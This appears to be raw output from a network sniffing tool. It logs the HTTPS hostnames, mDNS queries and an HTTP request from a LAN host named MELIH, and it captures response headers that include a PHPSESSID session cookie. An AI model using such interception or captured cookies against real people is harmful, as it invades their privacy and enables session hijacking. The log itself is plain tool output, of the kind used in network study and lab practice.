192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:07] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://cdn.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://www.googletagmanager.com
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://www.googletagmanager.com
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://uuidentity.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:08] [net.sniff.https] sni MELIH > https://uuidentity.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://pagead2.googlesyndication.com
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://pagead2.googlesyndication.com
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://www.google-analytics.com
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://www.google-analytics.com
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://uuapp.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:09] [net.sniff.https] sni MELIH > https://uuapp.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:10] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:10] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:12] [net.sniff.https] sni MELIH > https://uuidentity.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:12] [net.sniff.https] sni MELIH > https://uuidentity.plus4u.net
192.168.1.0/24 > 192.168.1.11  » [13:37:12] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:12] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:13] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:13] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:20] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:20] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:20] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:20] [net.sniff.https] sni MELIH > https://suggest.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:22] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://img-s-msn-com.akamaized.net
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://www.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:24] [net.sniff.https] sni MELIH > https://www.yandex.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:25] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:25] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:25] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://yabs.yandex.ru
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://yabs.yandex.ru
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
192.168.1.0/24 > 192.168.1.11  » [13:37:26] [net.sniff.https] sni MELIH > https://browser.events.data.msn.com
[13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://yastatic.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://favicon.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://favicon.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://favicon.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://favicon.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
[13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:28] [net.sniff.https] sni MELIH > https://avatars.mds.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:31] [net.sniff.https] sni MELIH > https://mc.yandex.ru
192.168.1.0/24 > 192.168.1.11  » [13:37:31] [net.sniff.https] sni MELIH > https://mc.yandex.ru
192.168.1.0/24 > 192.168.1.11  » [13:37:31] [net.sniff.https] sni MELIH > https://dr.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:31] [net.sniff.https] sni MELIH > https://dr.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:34] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:35] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:37:35] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:39] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:40] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:43] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:47] [net.sniff.https] sni MELIH > https://egress.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:47] [net.sniff.https] sni MELIH > https://egress.yandex.net
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://unicorncompany.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://unicorncompany.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://unicorncompany.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://unicorncompany.com.tr
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:49] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://use.fontawesome.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://use.fontawesome.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://use.fontawesome.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://use.fontawesome.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://fonts.googleapis.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.https] sni MELIH > https://fonts.googleapis.com
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:37:52] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:37:54] [net.sniff.https] sni MELIH > https://cdnjs.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:37:54] [net.sniff.https] sni MELIH > https://cdnjs.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:37:54] [net.sniff.https] sni MELIH > https://cdnjs.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:37:54] [net.sniff.https] sni MELIH > https://cdnjs.cloudflare.com
192.168.1.0/24 > 192.168.1.11  » [13:37:54] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:55] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:37:59] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:00] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:04] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:05] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:06] [net.sniff.mdns] mdns 192 : PTR query for _spotify-connect._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.https] sni MELIH > https://fd.api.iris.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.https] sni MELIH > https://fd.api.iris.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:07] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Cosmos._androidtvremote2._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:08] [net.sniff.mdns] mdns Cosmos : Unknown query for Android.local
192.168.1.0/24 > 192.168.1.11  » [13:38:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:09] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:38:09] [net.sniff.mdns] mdns Cosmos : ef775453-8a0b-79f1-4cfc-9f916e96680e.local is 192.168.1.2
192.168.1.0/24 > 192.168.1.11  » [13:38:09] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:10] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:11] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:11] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:38:11] [net.sniff.https] sni MELIH > https://login.live.com
192.168.1.0/24 > 192.168.1.11  » [13:38:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:13] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:13] [net.sniff.https] sni MELIH > https://self.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:13] [net.sniff.https] sni MELIH > https://self.events.data.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:15] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:21] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:21] [net.sniff.mdns] mdns 192.168.1.3 : PTR query for _8FBAE9A4._sub._googlecast._tcp.local
192.168.1.0/24 > 192.168.1.11  » [13:38:23] [net.sniff.mdns] mdns Cosmos : Android.local is 192.168.1.2, 2a02:e0:5b4e:4100:eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:eebe:5fff:fefe:2e9b, fe80::eebe:5fff:fefe:2e9b, 2a02:e0:5b18:3000:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:6946:ff1e:2903:99c5, 2a02:e0:5b4e:4100:7934:e71b:31be:e78d, 2a02:e0:5b18:3000:dc2:9eaf:5f8b:b7d
192.168.1.0/24 > 192.168.1.11  » [13:38:24] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:25] [net.sniff.mdns] mdns 192.168.1.3 : AAAA query for ef775453-8a0b-79f1-4cfc-9f916e96680e.local
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.dns] dns gateway > MELIH : nav-edge.smartscreen.microsoft.com is 20.82.250.189
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.dns] dns gateway > MELIH : nav-edge.smartscreen.microsoft.com is 20.82.250.189
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.http.request] http MELIH GET unicornitems.com/
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.http.request] http MELIH GET unicornitems.com/
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.https] sni MELIH > https://nav-edge.smartscreen.microsoft.com
192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (73 kB text/html; charset=UTF-8)

HTTP/1.1 200 OK
Upgrade: h2,h2c
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Link: <http://unicornitems.com/wp-json/>; rel="https://api.w.org/"
Content-Length: 13730
Server: Apache
X-Powered-By: PHP/7.3.33
Cache-Control: no-store, no-cache, must-revalidate
Vary: Accept-Encoding
Content-Encoding: gzip
Keep-Alive: timeout=5
Date: Sat, 29 Oct 2022 17:38:26 GMT
Connection: Upgrade, Keep-Alive
Pragma: no-cache
Set-Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; path=/
Content-Type: text/html; charset=UTF-8

192.168.1.0/24 > 192.168.1.11  » [13:38:27] [net.sniff.http.response] http 107.180.51.21:80 200 OK -> MELIH (929 B text/html; charset=UTF-8)

HTTP/1.1 200 OK
Date: Sat, 29 Oct 2022 17:38:26 GMT
Server: Apache
Set-Cookie: PHPSESSID=fa484f67eca2e5999c395824b07aa04c; path=/
Keep-Alive: timeout=5
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Pragma: no-cache
Connection: Upgrade, Keep-Alive
Content-Type: text/html; charset=UTF-8
X-Powered-By: PHP/7.3.33
Upgrade: h2,h2c
Vary: Accept-Encoding
Content-Length: 13730
Cache-Control: no-store, no-cache, must-revalidate
Link: <http://unicornitems.com/wp-json/>; rel="https://api.w.org/"
Content-Encoding: gzip

